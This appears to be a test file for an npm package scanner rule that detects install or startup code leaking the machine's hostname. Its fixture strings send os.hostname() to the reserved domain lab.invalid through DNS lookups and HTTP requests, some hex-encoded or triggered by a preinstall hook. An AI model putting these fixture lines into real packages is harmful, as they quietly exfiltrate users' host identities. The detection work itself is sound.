import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

const id = 'content-startup-host-disclosure';
// Non-executed fixture text. The reserved domain is never contacted.
const preamble = [
  "const os = require('node:os');",
  "const dns = require('node:dns');",
  "const client = require('node:https');",
  "const label = os.hostname().toLowerCase();",
].join('\n') + '\n';
const lookup = "dns.lookup(label + '.lab.invalid', () => {});";
const entries = (code: string, manifest: object) => [
  { path: 'package/package.json', content: JSON.stringify(manifest) },
  { path: 'package/index.js', content: code },
];
const scan = (code: string, manifest = {}) => analyzePackageTarball(makeTarball(entries(code, manifest)))
  .findings.find(f => f.ruleId === id);

describe('startup host identity evidence', () => {
  it('retains the independent benign cases both as normal modules and as installation entries', () => {
    const raw = readFileSync(new URL('./fixtures/startup-host-controls.jsonl', import.meta.url), 'utf8');
    const ids = new Set<string>();
    for (const line of raw.trim().split(/\r?\n/)) {
      const item = JSON.parse(line);
      assert.equal(typeof item.source, 'string');
      assert.ok(item.reason && item.id && !ids.has(item.id));
      ids.add(item.id);
      for (const manifest of [{}, { scripts: { install: 'node index.js' } }]) {
        assert.equal(scan(item.source, manifest), undefined, item.id);
      }
    }
    assert.equal(ids.size, 28);
  });

  it('follows a host-derived label to DNS or the authority of a built-in HTTP client', () => {
    const dns = scan(preamble + lookup);
    assert.equal(dns?.hostDisclosure?.channel, 'dns-name');
    assert.equal(dns?.lineNumber, 5);
    assert.equal(dns?.filePath, 'package/index.js');
    assert.equal(dns?.severity, 'high');
    assert.doesNotMatch(JSON.stringify(dns), /lab\.invalid/);
    const via = "const host = 'check-' + label + '.lab.invalid'; client.get({host, path: '/test'});";
    assert.equal(scan(preamble + via)?.hostDisclosure?.channel, 'http-host');
    assert.ok(scan(preamble + 'function report(){' + via + '} report();'));
    assert.ok(scan(preamble + 'const target = { hostname: label + ".lab.invalid" }; client.get(target);'));
  });

  it('recognizes plain substitutions and simple bounded normalizations', async () => {
    const code = preamble +
      "const tag = Buffer.from(os.hostname()).toString('hex').slice(0, 15);" +
      "const suffix = require('crypto'); const salt = suffix.randomBytes(3).toString('hex');" +
      'dns.lookup(`entry-${tag}.${salt}.lab.invalid`, () => {});';
    const tar = makeTarball(entries(code, { scripts: { preinstall: 'node index.js' }, main: 'x.js' }));
    const direct = analyzePackageTarball(tar);
    assert.ok(direct.findings.some(f => f.ruleId === id));
    assert.deepEqual(await scanPackageTarball(tar), direct);
    assert.ok(scan(preamble + "const part = (os.hostname() || 'n-a').toLowerCase().replace(/[^a-z0-9]/g,'-').slice(0, 24);" +
      "client.get({host: 'id-' + part + '.lab.invalid'});"));
  });

  it('requires a completed request carrying the same host value in its path and a header', () => {
    const call = "const req = client.request({host:'lab.invalid',path:`/test/${label}`,headers:{'x-test':label}});";
    assert.equal(scan(preamble + call + 'req.end();')?.hostDisclosure?.channel, 'http-path-header');
    for (const code of [call, call + 'another.end();', call + 'if(false) req.end();',
      call.replace('x-test\':label', "x-test':'plain'")+'req.end();',
      call.replace('lab.invalid', 'localhost')+'req.end();',
      call.replace('lab.invalid', '127.0.0.1')+'req.end();',
      call.replace('lab.invalid', 'service.internal')+'req.end();',
      call.replace('lab.invalid', '192.168.22.12')+'req.end();',
      call.replace('${label}', 'unit')+'req.end();']) assert.equal(scan(preamble + code), undefined, code);
  });

  it('requires an actual startup path, original bindings, and a named external suffix', () => {
    assert.equal(scan(preamble + lookup, {main:'other.js'}), undefined);
    assert.equal(scan(preamble + lookup, {type:'module'}), undefined);
    for (const code of [
      'function neverCalled(){' + lookup + '}', 'if(false){' + lookup + '}', '//' + lookup, JSON.stringify(lookup),
      'const fn = () => ' + lookup, 'dns.lookup("lab.invalid", () => {});',
      'label = "fixture";' + lookup, 'dns.lookup = mock;' + lookup,
      'function check(label){' + lookup + '} check("fixed");',
      "dns.lookup(label + '.local', noop);", "dns.lookup(label + '.corp.internal', noop);",
      "dns.lookup(label + '.lab.invalid' + unknown, noop);", "dns.lookup('prefix.invalid.'+label, noop);",
      "client.get({host: label + '.lab.invalid', hostname: 'localhost'});",
      "client.get({host: label + '.lab.invalid',socketPath:'/test'});",
      "client.get({host: label + '.lab.invalid',...opts});",
      "client.get({host: label + '.lab.invalid',host:'localhost'});",
      "client.get({host: label.slice(0,0) + '.lab.invalid'});",
      "client.get({host: label.replace(/.*/g,'') + '.lab.invalid'});",
      "client.get({host: 'demo.invalid',path: '/details/'+label});",
      'dns.lookup(`test-${notTheHost}.lab.invalid`, noop);',
    ]) assert.equal(scan(preamble + code), undefined, code);
    assert.equal(scan((preamble + lookup).replace('node:os','fake-os')), undefined);
    assert.equal(scan((preamble + lookup).replace('node:dns','fake-dns')), undefined);
    assert.equal(scan(preamble.replace('const label', 'os.hostname = mock; const label') + lookup), undefined);
    assert.ok(scan(preamble + 'os.hostname = mock;' + lookup));
    assert.equal(scan('const require = mock;\n' + preamble + lookup), undefined);
  });

  it('rejects disabled statements and calls without a usable DNS callback', () => {
    for (const code of [
      'return; ' + lookup, 'throw new Error(); ' + lookup, 'false && ' + lookup, 'true || ' + lookup,
      "dns.lookup(label + '.lab.invalid');", "dns.resolve(label + '.lab.invalid','A');",
      "dns.lookup(label + '.lab.invalid', {});", "dns.lookup(label + '.lab.invalid', missing);",
    ]) assert.equal(scan(preamble + code), undefined, code);
    assert.ok(scan(preamble + "function done(err) {} dns.resolve(label + '.lab.invalid','A',done);"));
    assert.ok(scan(preamble + "const done = () => {}; dns.lookup(label + '.lab.invalid',done);"));
    assert.ok(scan(preamble.replace('node:dns','node:dns/promises') + "dns.lookup(label + '.lab.invalid');"));
    assert.ok(scan(preamble + 'false && noop() || ' + lookup));
    assert.ok(scan(preamble + 'true || noop() && ignored();' + lookup));
  });

  it('reports a reached helper but keeps unrelated helpers and partial inputs out', () => {
    const run = (entry: string) => makeTarball([...entries(entry, {}), { path: 'package/child.js', content: preamble + lookup }]);
    const tar = run("require('./child');");
    assert.deepEqual(analyzePackageTarball(tar).findings.find(f => f.ruleId === id)?.startupPath,
      ['package/index.js', 'package/child.js']);
    assert.ok(!analyzePackageTarball(run('module.exports = {};')).findings.some(f => f.ruleId === id));
    const partial = analyzePackageTarball(tar, {maxTokensPerFile: 10});
    assert.equal(partial.summary.status, 'partial');
    assert.ok(!partial.findings.some(f => f.ruleId === id));
  });
});
